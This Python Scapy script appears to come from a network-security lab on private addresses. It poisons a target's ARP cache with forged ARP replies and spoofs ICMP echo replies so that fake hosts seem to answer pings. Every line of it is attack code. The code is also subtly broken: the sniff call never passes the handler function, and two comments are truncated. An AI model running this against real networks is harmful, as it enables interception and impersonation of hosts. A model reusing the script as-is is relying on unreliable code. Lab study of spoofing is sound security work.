#!/usr/bin/python3

from scapy.all import *

TARGET_IP = "10.9.0.5"
FAKE_IP = "10.9.0.99"
FAKE_MAC = "aa:bb:cc:dd:ee:ff"


def sniff_poison_spoof(packet):

    if ARP in packet:
        print("SENDING SPOOFED ARP REPLY MESSAGE.....")
        arp = ARP()
        arp.psrc = FAKE_IP
        arp.hwsrc = FAKE_MAC
        arp.pdst = TARGET_IP
        arp.hwdst = getmacbyip(TARGET_IP)
        arp.op = 2
        send(arp, verbose=False)
        print("ARP Cache Poison Complete!!!!")

    if ICMP in packet:
        src = packet[IP].src
        dst = packet[IP].dst
        id = packet[ICMP].id
        seq = packet[ICMP].seq
        ttl = packet[IP].ttl
        load = packet[ICMP].load

        # Create IP header by swapping source and destination ip addr>
        ip = IP(src=dst, dst=src)

        # Create ICMP header with same id and seq but type = 0 (ICMP >
        icmp = ICMP(type=0, id=id, seq=seq)
        raw_data = load

        # Construct newpacket and send it
        newpacket = ip / icmp / raw_data
        send(newpacket, verbose=0)

        print(
            "send {} bytes to {}: icmp_seq={} ttl={}".format(len(load), dst, seq, ttl)
        )


filter = f"(arp and src host {TARGET_IP} and dst host {FAKE_IP}) or (icmp and not icmp[0] == 0)"


pkt = sniff(iface="br-357ad1915cb6", filter=filter)
